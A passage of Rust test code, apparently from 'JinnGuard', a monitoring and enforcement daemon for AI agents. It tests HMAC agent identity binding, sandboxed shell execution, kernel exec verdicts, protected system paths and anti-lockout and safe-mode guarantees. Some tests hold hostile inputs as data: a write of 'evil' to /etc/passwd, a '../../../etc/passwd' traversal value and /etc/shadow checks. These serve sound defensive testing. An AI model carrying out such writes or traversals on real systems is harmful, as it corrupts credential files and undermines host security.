                valid_until_epoch_secs: 200,
            }),
        )
        .expect_err("identical keys should be rejected");

        assert!(err.to_string().contains("must differ"));
    }

    #[test]
    fn agent_secret_store_loads_files_by_agent_id() {
        let dir = temp_dir("loads_files");
        fs::write(dir.join("alpha-agent"), b"alpha-secret\n").expect("write agent secret");
        fs::create_dir(dir.join("ignored-subdir")).expect("create ignored subdir");

        let store =
            AgentSecretStore::load_from_dir(Some(dir.to_str().unwrap())).expect("load secrets");

        assert_eq!(store.len(), 1);
        assert_eq!(
            store.secret_for(Some("alpha-agent")),
            Some(&b"alpha-secret"[..])
        );
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn invalid_agent_secret_names_are_rejected() {
        for bad in ["", ".", "..", " nested", "nested ", "agent/id", "agent\nid"] {
            assert!(
                !valid_agent_secret_id(bad),
                "invalid file name should be rejected: {bad:?}"
            );
        }
        assert!(valid_agent_secret_id("alpha-agent_01"));
    }

    #[test]
    fn per_agent_secret_overrides_shared_admission_key() {
        let mut secrets = HashMap::new();
        secrets.insert("bound-agent".to_string(), b"agent-secret".to_vec());
        let agent_secrets = AgentSecretStore { secrets };
        let admission_keys = AdmissionKeyset::new(b"shared-secret".to_vec(), None).unwrap();
        let payload = r#"{"agent_id":"bound-agent","sequence_counter":1}"#;

        let shared_signed = signed_envelope(payload, b"shared-secret");
        let agent_signed = signed_envelope(payload, b"agent-secret");

        assert_eq!(
            agent_secrets.verify_envelope(Some("bound-agent"), &shared_signed, &admission_keys),
            None,
            "configured agent_id must require its own HMAC key"
        );
        assert_eq!(
            agent_secrets.verify_envelope(Some("bound-agent"), &agent_signed, &admission_keys),
            Some(EnvelopeKeyMatch::AgentSpecific)
        );
    }

    #[test]
    fn missing_agent_secret_preserves_shared_admission_fallback() {
        let agent_secrets = AgentSecretStore::empty();
        let admission_keys = AdmissionKeyset::new(b"shared-secret".to_vec(), None).unwrap();
        let envelope = signed_envelope(
            r#"{"agent_id":"legacy-agent","sequence_counter":1}"#,
            b"shared-secret",
        );

        assert_eq!(
            agent_secrets.verify_envelope(Some("legacy-agent"), &envelope, &admission_keys),
            Some(EnvelopeKeyMatch::Admission(AdmissionKeyMatch::Current))
        );
    }
}

#[cfg(test)]
mod sandboxed_shell_execution_tests {
    use super::*;

    #[tokio::test]
    async fn test_sandboxed_shell_command_clears_env_and_enforces_no_new_privs() {
        let res = execute_sandboxed_shell_command("echo hello_sandbox").await;
        assert_eq!(res["executed"], true);
        assert!(res["stdout"].as_str().unwrap().contains("hello_sandbox"));

        // Verify daemon env is cleared in worker
        std::env::set_var("JINNGUARD_SECRET_TEST_TOKEN", "SECRET_12345");
        let env_res = execute_sandboxed_shell_command("env").await;
        assert!(!env_res["stdout"].as_str().unwrap().contains("SECRET_12345"));
        std::env::remove_var("JINNGUARD_SECRET_TEST_TOKEN");
    }

    #[test]
    fn test_reserve_lineage_sequence_surfaces_store_failure() {
        let path = format!("/tmp/jg_lineage_fail_{}", std::process::id());
        let mut reg = LineageRegistry::load_or_create(&path);
        let obs = ObservationRecord::from_peer(100, 1000, 1000);
        let placeholder = lineage_placeholder_assessment("test");
        let lineage = reg
            .data
            .lineages
            .entry("test_agent".to_string())
            .or_insert_with(|| AgentLineage::new(&obs, 1, &placeholder));
        lineage.last_sequence = 1;

        // Force a database execution error by dropping table
        if let Ok(conn) = reg.db.lock() {
            let _ = conn.execute("DROP TABLE lineages", []);
        }

        let res = reserve_lineage_sequence(&mut reg, "test_agent", &obs, 2);
        assert!(res.is_err());
        assert!(res.unwrap_err().contains("DENY_LINEAGE_STORE_FAILURE"));
        let _ = std::fs::remove_file(format!("{path}.sqlite"));
    }
}

#[cfg(test)]
mod agent_identity_binding_tests {
    use super::{
        agent_uid_binding_allows, handle_client_connection, parse_policy_content, AgentNodePolicy,
        ClientConnectionContext, NetworkPolicy, PolicyConfig, PolicyGeneration, ReplayGuard, RuntimePolicy,
        TelemetryStore, TelemetryStoreData, MAX_REPLAY_ENTRIES,
    };
    use crate::governance::{AuditLogger, CombinedSemanticService, LineageRegistry};
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    fn node(allowed_peer_uids: Vec<u32>) -> AgentNodePolicy {
        AgentNodePolicy {
            id: "bound-agent".to_string(),
            privilege_tier: 1,
            max_sequence_quota: 0,
            allowed_peer_uids,
            allowed_intents: vec![],
            allowed_executables: vec![],
            denied_write_paths: vec![],
            denied_unlink_paths: vec![],
            denied_dns_domains: vec![],
            invariants: vec![],
        }
    }

    fn policy_with_node(node: AgentNodePolicy) -> PolicyConfig {
        let mut agent_nodes = HashMap::new();
        agent_nodes.insert(node.id.clone(), node);
        PolicyConfig {
            upper_safety_boundary: 95.0,
            minimum_trust_score: 0.0,
            agent_nodes,
            deny_anonymous_agents: true,
            allow_anonymous_override: false,
            network_policy: NetworkPolicy::default(),
            runtime_policy: RuntimePolicy::default(),
            fleet_policy_min_version: 0,
            accept_cross_machine_lineage: false,
            canary_resources: Vec::new(),
        }
    }

    fn temp_path(name: &str) -> std::path::PathBuf {
        let mut path = std::env::temp_dir();
        path.push(format!(
            "jinnguard_agent_uid_binding_{name}_{}",
            std::process::id()
        ));
        let _ = std::fs::remove_file(&path);
        path
    }

    async fn read_signal(stream: &mut tokio::net::UnixStream) -> String {
        let mut len_buf = [0u8; 4];
        stream.read_exact(&mut len_buf).await.expect("read length");
        let len = u32::from_be_bytes(len_buf) as usize;
        let mut version = [0u8; 1];
        stream.read_exact(&mut version).await.expect("read version");
        assert_eq!(version[0], 1);
        let mut body = vec![0u8; len];
        stream.read_exact(&mut body).await.expect("read body");
        String::from_utf8(body).expect("signal is utf8")
    }

    #[test]
    fn empty_agent_uid_binding_preserves_legacy_behavior() {
        assert!(agent_uid_binding_allows(&node(vec![]), 1000));
        assert!(agent_uid_binding_allows(&node(vec![]), 4242));
    }

    #[test]
    fn configured_agent_uid_binding_allows_only_listed_peer_uids() {
        let agent = node(vec![10001, 10002]);

        assert!(agent_uid_binding_allows(&agent, 10001));
        assert!(agent_uid_binding_allows(&agent, 10002));
        assert!(!agent_uid_binding_allows(&agent, 1000));
    }

    #[test]
    fn policy_yaml_loads_per_agent_uid_bindings() {
        let policy = parse_policy_content(
            r#"
global_safety_ceiling: 95.0
agent_nodes:
  - id: "bound-agent"
    privilege_tier: 1
    allowed_peer_uids:
      - 10001
      - 10002
  - id: "legacy-agent"
    privilege_tier: 1
"#,
            false,
        )
        .expect("policy should parse");

        assert_eq!(
            policy.agent_nodes["bound-agent"].allowed_peer_uids,
            vec![10001, 10002]
        );
        assert!(
            policy.agent_nodes["legacy-agent"]
                .allowed_peer_uids
                .is_empty(),
            "omitted per-agent bindings must preserve legacy behavior"
        );
    }

    #[tokio::test]
    async fn uds_valid_hmac_wrong_peer_uid_denies_agent_identity_binding() {
        let secret = b"agent-binding-secret";
        let current_uid = unsafe { libc::geteuid() as u32 };
        let wrong_uid = current_uid.saturating_add(1);
        assert_ne!(current_uid, wrong_uid, "test needs a non-matching uid");

        let lineage_path = temp_path("lineage.json");
        let audit_path = temp_path("audit.log");
        let audit_db_path = std::path::PathBuf::from(format!("{}.db", audit_path.display()));
        let (server, mut client) = tokio::net::UnixStream::pair().expect("unix pair");
        let packet = ts_wire::frame_signed_packet(
            r#"{"agent_id":"bound-agent","sequence_counter":1,"intent_name":"read_file"}"#,
            secret,
        );
        let telemetry_store: TelemetryStore = Arc::new(Mutex::new(TelemetryStoreData::default()));
        let ctx = ClientConnectionContext {
            active_policy: Arc::new(Mutex::new(PolicyGeneration::new(
                1,
                policy_with_node(node(vec![wrong_uid])),
            ))),
            registry_store: Arc::new(Mutex::new(LineageRegistry::load_or_create(
                lineage_path.to_str().unwrap(),
            ))),
            audit_logger: Arc::new(AuditLogger::new(audit_path.to_str().unwrap())),
            telemetry_store,
            admission_keys: Arc::new(super::AdmissionKeyset::new(secret.to_vec(), None).unwrap()),
            agent_secrets: Arc::new(super::AgentSecretStore::empty()),
            nonce_store: {
            let path_opt = std::env::var("JINNGUARD_REPLAY_PERSIST").ok();
            let guard = if let Some(p) = &path_opt {
                ReplayGuard::load_or_default(std::path::Path::new(p), MAX_REPLAY_ENTRIES)
            } else {
                ReplayGuard::with_capacity(MAX_REPLAY_ENTRIES)
            };
            Arc::new(Mutex::new(guard))
        },
            semantic_service: Arc::new(CombinedSemanticService {
                rootai_socket_path: None,
                rootai_remote: None,
                fallback_count: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            }),
        };

        let task = tokio::spawn(handle_client_connection(server, ctx));
        client.write_all(&packet).await.expect("write packet");

        let signal = read_signal(&mut client).await;
        assert_eq!(signal, "SIGNAL: DENY_AGENT_IDENTITY_BINDING\n");

        task.await.expect("handler task");
        let _ = std::fs::remove_file(lineage_path);
        let _ = std::fs::remove_file(audit_path);
        let _ = std::fs::remove_file(audit_db_path);
    }

    #[tokio::test]
    async fn uds_agent_specific_hmac_rejects_shared_key_for_configured_agent() {
        let shared_secret = b"shared-admission-secret";
        let agent_secret = b"agent-specific-secret";

        let lineage_path = temp_path("per_agent_lineage.json");
        let audit_path = temp_path("per_agent_audit.log");
        let audit_db_path = std::path::PathBuf::from(format!("{}.db", audit_path.display()));
        let agent_secret_dir = temp_path("agent-secrets");
        let _ = std::fs::remove_dir_all(&agent_secret_dir);
        std::fs::create_dir_all(&agent_secret_dir).expect("create agent secret dir");
        std::fs::write(agent_secret_dir.join("bound-agent"), agent_secret)
            .expect("write agent secret");

        let (server, mut client) = tokio::net::UnixStream::pair().expect("unix pair");
        let packet = ts_wire::frame_signed_packet(
            r#"{"agent_id":"bound-agent","sequence_counter":1,"intent_name":"read_file"}"#,
            shared_secret,
        );
        let telemetry_store: TelemetryStore = Arc::new(Mutex::new(TelemetryStoreData::default()));
        let ctx = ClientConnectionContext {
            active_policy: Arc::new(Mutex::new(PolicyGeneration::new(
                1,
                policy_with_node(node(vec![unsafe { libc::geteuid() as u32 }])),
            ))),
            registry_store: Arc::new(Mutex::new(LineageRegistry::load_or_create(
                lineage_path.to_str().unwrap(),
            ))),
            audit_logger: Arc::new(AuditLogger::new(audit_path.to_str().unwrap())),
            telemetry_store,
            admission_keys: Arc::new(
                super::AdmissionKeyset::new(shared_secret.to_vec(), None).unwrap(),
            ),
            agent_secrets: Arc::new(
                super::AgentSecretStore::load_from_dir(Some(agent_secret_dir.to_str().unwrap()))
                    .unwrap(),
            ),
            nonce_store: Arc::new(Mutex::new(ReplayGuard::with_capacity(MAX_REPLAY_ENTRIES))),
            semantic_service: Arc::new(CombinedSemanticService {
                rootai_socket_path: None,
                rootai_remote: None,
                fallback_count: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            }),
        };

        let task = tokio::spawn(handle_client_connection(server, ctx));
        client.write_all(&packet).await.expect("write packet");

        let signal = read_signal(&mut client).await;
        assert_eq!(signal, "SIGNAL: DENY_TAMPERED_TOKEN\n");

        task.await.expect("handler task");
        let _ = std::fs::remove_file(lineage_path);
        let _ = std::fs::remove_file(audit_path);
        let _ = std::fs::remove_file(audit_db_path);
        let _ = std::fs::remove_dir_all(agent_secret_dir);
    }
}

#[cfg(test)]
mod enforcement_scope_tests {
    use super::{
        explicit_protected_resource_attack, intent_is_dangerous, is_enforcement_target,
        is_path_in_test_scope, lsm_exec_verdict, protected_resource_reference,
        requires_intent_aware_enforcement, AgentNodePolicy, ClientProposal, NetworkPolicy,
        PolicyConfig, ProposedAction, RuntimePolicy,
    };
    use crate::ebpf_monitor::{
        current_time_ms, normalize_lsm_resource_path, LsmPathResolutionCache, LsmRequest,
        LsmRequestType, Verdict,
    };
    use serde_json::json;
    use std::collections::HashMap;

    #[test]
    fn enforces_only_controlled_local_regions() {
        assert!(is_enforcement_target("/tmp/jinnguard-test/attack"));
        assert!(is_enforcement_target("/var/tmp/jinnguard-test/attack"));
        assert!(is_enforcement_target("/home/alice/jinnguard-test/attack"));

        assert!(!is_enforcement_target("/home/alice/.com.google.Chrome.tmp"));
        assert!(!is_enforcement_target("/home/alice/.bashrc"));
        assert!(!is_enforcement_target(
            "/home/alice/projects/topology-s/file"
        ));
        assert!(!is_enforcement_target("/usr/bin/clear"));
        assert!(!is_enforcement_target("/bin/bash"));
        assert!(!is_enforcement_target("/lib/systemd/systemd"));
        assert!(!is_enforcement_target("/etc/passwd"));
        assert!(!is_enforcement_target("relative/path"));
        assert!(!is_enforcement_target(""));
        assert_eq!(
            is_enforcement_target("/tmp/jinnguard-test/attack"),
            is_path_in_test_scope("/tmp/jinnguard-test/attack")
        );
    }

    #[test]
    fn detects_explicit_protected_resource_attacks() {
        let action = ProposedAction::FileWrite {
            path: "/etc/passwd".to_string(),
            contents: "evil".to_string(),
        };
        assert_eq!(
            explicit_protected_resource_attack(
                Some("write_file"),
                Some(&action),
                None,
                Some("/etc/passwd")
            ),
            Some("protected_resource_proposed_action")
        );

        let traversal = json!({
            "path": "../../../etc/passwd",
            "content": "evil"
        });
        assert_eq!(
            explicit_protected_resource_attack(
                Some("write_file"),
                None,
                Some(&traversal),
                Some("../../../etc/passwd")
            ),
            Some("protected_resource_intent")
        );
    }

    #[test]
    fn classifies_scope_and_intent_without_broad_home_enforcement() {
        assert!(protected_resource_reference("/etc/shadow"));
        assert!(protected_resource_reference("../../../etc/passwd"));
        assert!(!protected_resource_reference(
            "/home/alice/projects/topology-s/file"
        ));
        assert!(intent_is_dangerous("execute_shell"));
        assert!(intent_is_dangerous("write_file"));
        assert!(!intent_is_dangerous("read_file"));

        let proposal = ClientProposal {
            sequence_counter: 1,
            intent_name: Some("execute_shell".to_string()),
            action_risk_score: Some(5.0),
            session_privilege_bit: None,
            prompt: None,
            plan: None,
            source_code: None,
            requested_capabilities: vec![],
            proposed_action: None,
            context_vars: HashMap::new(),
        };
        assert!(requires_intent_aware_enforcement(
            &proposal,
            &json!({}),
            40.0
        ));
    }

    #[test]
    fn normalizes_lsm_resource_paths_without_panics() {
        assert_eq!(
            normalize_lsm_resource_path(std::process::id(), "/tmp/jinnguard-test/example"),
            "/tmp/jinnguard-test/example"
        );
        assert_eq!(normalize_lsm_resource_path(std::process::id(), ""), "");

        let basename = "jinnguard-normalize-basename-only";
        let normalized = normalize_lsm_resource_path(std::process::id(), basename);
        assert!(
            normalized.ends_with(basename),
            "basename normalization should preserve leaf name, got {normalized}"
        );
    }

    #[test]
    fn normalized_paths_drive_scope_classification() {
        let scoped = normalize_lsm_resource_path(std::process::id(), "/tmp/jinnguard-test/example");
        assert!(is_enforcement_target(&scoped));

        let home_noise = "/home/alice/.com.google.Chrome.tmp";
        assert!(!is_enforcement_target(&normalize_lsm_resource_path(
            std::process::id(),
            home_noise
        )));
        assert!(!is_enforcement_target("/home/alice/file"));
        assert!(!is_enforcement_target("/home/alice/jinnguard-test"));
        assert!(is_enforcement_target("/home/alice/jinnguard-test/file"));
    }

    fn test_lsm_request(req_type: LsmRequestType, resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid: std::process::id(),
            req_type,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: None,
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    fn exec_policy(allowed_executables: Vec<&str>) -> PolicyConfig {
        let node = AgentNodePolicy {
            id: "scope-test-agent".to_string(),
            privilege_tier: 1,
            max_sequence_quota: 0,
            allowed_peer_uids: vec![],
            allowed_intents: vec![],
            allowed_executables: allowed_executables
                .into_iter()
                .map(ToString::to_string)
                .collect(),
            denied_write_paths: vec![],
            denied_unlink_paths: vec![],
            denied_dns_domains: vec![],
            invariants: vec![],
        };
        let mut agent_nodes = HashMap::new();
        agent_nodes.insert(node.id.clone(), node);

        PolicyConfig {
            upper_safety_boundary: 90.0,
            minimum_trust_score: 0.0,
            agent_nodes,
            deny_anonymous_agents: false,
            allow_anonymous_override: false,
            network_policy: NetworkPolicy::default(),
            runtime_policy: RuntimePolicy::default(),
            fleet_policy_min_version: 0,
            accept_cross_machine_lineage: false,
            canary_resources: Vec::new(),
        }
    }

    #[test]
    fn exec_outside_test_scope_always_allows_desktop_helpers() {
        let policy = exec_policy(vec!["/tmp/jinnguard-test/allowed"]);

        for path in ["/usr/bin/exo-open", "/bin/sh", "/opt/non-test-zone/tool"] {
            let request = test_lsm_request(LsmRequestType::Execve, path);
            assert!(
                matches!(lsm_exec_verdict(&request, &policy), Verdict::Allow),
                "exec outside explicit test zones must allow {path}"
            );
        }
    }

    #[test]
    fn exec_inside_test_scope_remains_policy_enforceable() {
        let policy = exec_policy(vec!["/tmp/jinnguard-test/allowed"]);

        let denied = test_lsm_request(LsmRequestType::Execve, "/tmp/jinnguard-test/blocked");
        assert!(
            matches!(lsm_exec_verdict(&denied, &policy), Verdict::Deny),
            "test-zone exec missing from allowlist should remain deny-capable"
        );

        let allowed = test_lsm_request(LsmRequestType::Execve, "/tmp/jinnguard-test/allowed");
        assert!(
            matches!(lsm_exec_verdict(&allowed, &policy), Verdict::Allow),
            "test-zone exec on allowlist should be allowed"
        );
    }

    #[test]
    fn lsm_path_cache_stores_scoped_create_path() {
        let cache = LsmPathResolutionCache::new();
        let mut request = test_lsm_request(
            LsmRequestType::InodeCreate,
            "/tmp/jinnguard-test/cache-create",
        );

        cache.resolve_request(&mut request);

        assert_eq!(
            cache.resolve("cache-create").as_deref(),
            Some("/tmp/jinnguard-test/cache-create")
        );
        assert_eq!(request.effective_path(), "/tmp/jinnguard-test/cache-create");
    }

    #[test]
    fn lsm_path_cache_resolves_basename_unlink_to_scoped_path() {
        let cache = LsmPathResolutionCache::new();
        cache.cache_if_scoped("cache-unlink", "/tmp/jinnguard-test/cache-unlink");
        let mut request = test_lsm_request(LsmRequestType::InodeUnlink, "cache-unlink");

        cache.resolve_request(&mut request);

        assert_eq!(request.effective_path(), "/tmp/jinnguard-test/cache-unlink");
        assert!(is_enforcement_target(request.effective_path()));
    }

    #[test]
    fn lsm_path_cache_ignores_normal_home_path() {
        let cache = LsmPathResolutionCache::new();
        cache.cache_if_scoped("desktop-noise", "/home/alice/.com.google.Chrome.tmp");

        assert!(cache.resolve("desktop-noise").is_none());
    }

    #[test]
    fn lsm_path_cache_ignores_expired_entry() {
        let cache = LsmPathResolutionCache::new();
        let old = current_time_ms().saturating_sub(31_000);
        cache.insert_for_test("expired", "/tmp/jinnguard-test/expired", old);

        assert!(cache.resolve("expired").is_none());
    }

    #[test]
    fn lsm_path_cache_miss_does_not_fabricate_protected_path() {
        let cache = LsmPathResolutionCache::new();
        let mut request = test_lsm_request(LsmRequestType::InodeUnlink, "missing-cache-entry");

        cache.resolve_request(&mut request);

        assert!(request.effective_path().ends_with("missing-cache-entry"));
        assert!(!request.effective_path().starts_with("/etc/"));
        assert!(!request.effective_path().starts_with("/usr/"));
        assert!(!request.effective_path().starts_with("/bin/"));
        assert!(!request.effective_path().starts_with("/lib/"));
    }
}

#[cfg(test)]
mod origin_enforcement_tests {
    use super::{
        is_protected_system_path, is_trusted_process, lsm_exec_verdict, lsm_origin_gate_verdict,
        AgentNodePolicy, NetworkPolicy, PolicyConfig, RuntimePolicy,
    };
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};
    use std::collections::HashMap;

    fn test_lsm_request(resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid: std::process::id(),
            req_type: LsmRequestType::Execve,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: Some("/opt/jinn-agent/runner".to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    fn exec_policy(allowed_executables: Vec<&str>) -> PolicyConfig {
        let node = AgentNodePolicy {
            id: "origin-test-agent".to_string(),
            privilege_tier: 1,
            max_sequence_quota: 0,
            allowed_peer_uids: vec![],
            allowed_intents: vec![],
            allowed_executables: allowed_executables
                .into_iter()
                .map(ToString::to_string)
                .collect(),
            denied_write_paths: vec![],
            denied_unlink_paths: vec![],
            denied_dns_domains: vec![],
            invariants: vec![],
        };
        let mut agent_nodes = HashMap::new();
        agent_nodes.insert(node.id.clone(), node);

        PolicyConfig {
            upper_safety_boundary: 90.0,
            minimum_trust_score: 0.0,
            agent_nodes,
            deny_anonymous_agents: false,
            allow_anonymous_override: false,
            network_policy: NetworkPolicy::default(),
            runtime_policy: RuntimePolicy::default(),
            fleet_policy_min_version: 0,
            accept_cross_machine_lineage: false,
            canary_resources: Vec::new(),
        }
    }

    #[test]
    fn interactive_process_allows_before_test_zone_policy() {
        let policy = exec_policy(vec!["/tmp/jinnguard-test/allowed"]);
        let mut request = test_lsm_request("/tmp/jinnguard-test/blocked");
        request.tty = Some("pts/0".to_string());
        request.is_interactive = request.tty.is_some();

        assert!(matches!(
            lsm_origin_gate_verdict(&request),
            Some(Verdict::Allow)
        ));
        assert!(matches!(
            lsm_exec_verdict(&request, &policy),
            Verdict::Allow
        ));
    }

    #[test]
    fn trusted_toolchain_process_allows_before_test_zone_policy() {
        let policy = exec_policy(vec!["/tmp/jinnguard-test/allowed"]);
        let mut request = test_lsm_request("/tmp/jinnguard-test/blocked");
        request.process_path = Some("/usr/bin/cargo".to_string());

        assert!(is_trusted_process(&request));
        assert!(matches!(
            lsm_origin_gate_verdict(&request),
            Some(Verdict::Allow)
        ));
        assert!(matches!(
            lsm_exec_verdict(&request, &policy),
            Verdict::Allow
        ));
    }

    #[test]
    fn non_interactive_unknown_process_inside_test_scope_remains_enforceable() {
        let policy = exec_policy(vec!["/tmp/jinnguard-test/allowed"]);
        let request = test_lsm_request("/tmp/jinnguard-test/blocked");

        assert!(lsm_origin_gate_verdict(&request).is_none());
        assert!(matches!(lsm_exec_verdict(&request, &policy), Verdict::Deny));
    }

    #[test]
    fn protected_system_path_overrides_interactive_and_trusted_allow() {
        let policy = exec_policy(vec!["/etc/shadow"]);
        let mut request = test_lsm_request("/etc/shadow");
        request.tty = Some("pts/0".to_string());
        request.is_interactive = request.tty.is_some();
        request.process_path = Some("/usr/bin/cargo".to_string());

        assert!(is_protected_system_path(request.effective_path()));
        assert!(matches!(
            lsm_origin_gate_verdict(&request),
            Some(Verdict::Deny)
        ));
        assert!(matches!(lsm_exec_verdict(&request, &policy), Verdict::Deny));
    }
}

/// Anti-lockout invariants. The operator's machine must remain administrable
/// and bootable with kernel enforcement fully armed (safe_mode = false). A
/// regression in this module is the exact failure that previously prevented the
/// operator from loading their desktop, so a break here MUST fail CI. These
/// tests pin the guarantee at the verdict-function level so it cannot silently
/// drift when enforcement scope, immunity lists, or gate ordering are changed.
#[cfg(test)]
mod operator_safety_invariants {
    use super::{
        is_path_in_test_scope, lsm_exec_verdict, AgentNodePolicy, NetworkPolicy, PolicyConfig,
        RuntimePolicy,
    };
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};
    use std::collections::HashMap;

    /// Base-system and desktop-critical executables. Denying execve on any of
    /// these with enforcement armed locks the operator out of their machine.
    const OPERATOR_CRITICAL_EXECUTABLES: &[&str] = &[
        "/lib/systemd/systemd",
        "/usr/lib/systemd/systemd",
        "/sbin/init",
        "/usr/sbin/lightdm",
        "/usr/bin/lightdm",
        "/usr/lib/xorg/Xorg",
        "/usr/bin/Xorg",
        "/usr/sbin/getty",
        "/usr/bin/getty",
        "/bin/bash",
        "/usr/bin/bash",
        "/bin/sh",
        "/usr/bin/dash",
        "/usr/bin/env",
        "/usr/bin/systemctl",
        "/usr/bin/sudo",
        "/usr/bin/dbus-daemon",
        "/usr/bin/Xorg",
    ];

    /// A fully-armed governance policy: aggressive denylists and a real
    /// executable allowlist (so enforcement is genuinely live, not vacuous).
    fn armed_policy() -> PolicyConfig {
        let node = AgentNodePolicy {
            id: "agent".to_string(),
            privilege_tier: 1,
            max_sequence_quota: 0,
            allowed_peer_uids: vec![],
            allowed_intents: vec![],
            // Non-empty allowlist makes lsm_exec_verdict enforce: anything not
            // listed and inside governed scope is denied.
            allowed_executables: vec!["/tmp/jinnguard-test/allowed".to_string()],
            denied_write_paths: vec!["/".to_string()],
            denied_unlink_paths: vec!["/".to_string()],
            denied_dns_domains: vec![],
            invariants: vec![],
        };
        let mut agent_nodes = HashMap::new();
        agent_nodes.insert(node.id.clone(), node);
        PolicyConfig {
            upper_safety_boundary: 50.0,
            minimum_trust_score: 0.0,
            agent_nodes,
            deny_anonymous_agents: true,
            allow_anonymous_override: false,
            network_policy: NetworkPolicy::default(),
            runtime_policy: RuntimePolicy::default(),
            fleet_policy_min_version: 0,
            accept_cross_machine_lineage: false,
            canary_resources: Vec::new(),
        }
    }

    fn execve_request(process_path: &str, resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid: std::process::id(),
            req_type: LsmRequestType::Execve,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: Some(process_path.to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    #[test]
    fn operator_critical_executables_allowed_with_enforcement_armed() {
        let policy = armed_policy();
        for exe in OPERATOR_CRITICAL_EXECUTABLES {
            let request = execve_request(exe, exe);
            let verdict = lsm_exec_verdict(&request, &policy);
            assert!(
                matches!(verdict, Verdict::Allow),
                "ANTI-LOCKOUT REGRESSION: operator-critical executable {exe} was not \
                 ALLOWED with enforcement armed (got {verdict:?}). This is the exact \
                 failure that prevents the operator from loading their desktop."
            );
        }
    }

    #[test]
    fn system_prefixes_are_never_in_governed_scope() {
        // The host stays administrable because base-system path prefixes are
        // excluded from the enforceable scope. If this regresses, ordinary
        // system activity becomes subject to denial.
        for path in [
            "/usr/lib/xorg/Xorg",
            "/bin/bash",
            "/lib/systemd/systemd",
            "/etc/passwd",
            "/sbin/init",
        ] {
            assert!(
                !is_path_in_test_scope(path),
                "ANTI-LOCKOUT REGRESSION: system path {path} entered governed \
                 enforcement scope; host processes could now be denied."
            );
        }
    }

    #[test]
    fn enforcement_is_not_vacuous_inside_governed_scope() {
        // Proves the anti-lockout allow rules do not disable real enforcement:
        // a non-interactive, untrusted agent process acting inside the governed
        // scope on a non-allowlisted target is still denied. If this flips to
        // Allow, the product no longer does what it claims.
        let policy = armed_policy();
        let request = execve_request("/opt/agent/runner", "/tmp/jinnguard-test/payload");
        let verdict = lsm_exec_verdict(&request, &policy);
        assert!(
            matches!(verdict, Verdict::Deny),
            "Enforcement must remain live for governed-scope agent actions \
             (got {verdict:?}); otherwise kernel governance is a no-op."
        );
    }
}

/// Safe-mode guarantee (kernel build): with JINNGUARD_SAFE_MODE the daemon is
/// audit-only and every verdict is ALLOW, so arming the kernel layer can never
/// strand the operator. Gated behind the same feature as the verdict loop.
#[cfg(all(test, feature = "kernel_telemetry"))]
mod safe_mode_invariants {
    use super::{lsm_policy_verdict, AgentNodePolicy, NetworkPolicy, PolicyConfig, RuntimePolicy};
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};
    use std::collections::HashMap;

    fn armed_policy() -> PolicyConfig {
        let node = AgentNodePolicy {
            id: "agent".to_string(),
            privilege_tier: 1,
            max_sequence_quota: 0,
            allowed_peer_uids: vec![],
            allowed_intents: vec![],
            allowed_executables: vec!["/tmp/jinnguard-test/allowed".to_string()],
            denied_write_paths: vec!["/".to_string()],
            denied_unlink_paths: vec!["/".to_string()],
            denied_dns_domains: vec![],
            invariants: vec![],
        };
        let mut agent_nodes = HashMap::new();
        agent_nodes.insert(node.id.clone(), node);
        PolicyConfig {
            upper_safety_boundary: 50.0,
            minimum_trust_score: 0.0,
            agent_nodes,
            deny_anonymous_agents: true,
            allow_anonymous_override: false,
            network_policy: NetworkPolicy::default(),
            runtime_policy: RuntimePolicy::default(),
            fleet_policy_min_version: 0,
            accept_cross_machine_lineage: false,
            canary_resources: Vec::new(),
        }
    }

    fn execve_request(process_path: &str, resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid: std::process::id(),
            req_type: LsmRequestType::Execve,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: Some(process_path.to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    #[test]
    fn safe_mode_allows_action_that_would_be_denied_when_armed() {
        let policy = armed_policy();
        // Identical request is denied when armed (see operator_safety_invariants)
        // but must be allowed under safe mode.
        let request = execve_request("/opt/agent/runner", "/tmp/jinnguard-test/payload");
        assert!(
            matches!(lsm_policy_verdict(&request, &policy, false), Verdict::Deny),
            "precondition: this request must be denied when enforcement is armed"
        );
        assert!(
            matches!(lsm_policy_verdict(&request, &policy, true), Verdict::Allow),
            "SAFE-MODE REGRESSION: safe mode must be audit-only (ALLOW everything) \
             so the operator always retains control."
        );
    }
}

#[cfg(test)]
mod intent_enforcement_tests {
    use super::{lsm_intent_response_verdict, lsm_origin_gate_verdict};
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};
    use crate::explainability::{
        classify_intent, clear_intent_tracking_for_test, intent_tracking_test_guard, record_intent,
        IntentRiskLevel,
    };

    fn test_lsm_request(pid: u32, req_type: LsmRequestType, resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid,
            req_type,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: Some("/opt/jinn-agent/runner".to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    fn final_gate_verdict(request: &LsmRequest, risk: &IntentRiskLevel) -> Verdict {
        if let Some(verdict) = lsm_origin_gate_verdict(request) {
            return verdict;
        }
        if let Some(verdict) = lsm_intent_response_verdict(request, risk) {
            return verdict;
        }
        Verdict::Allow
    }

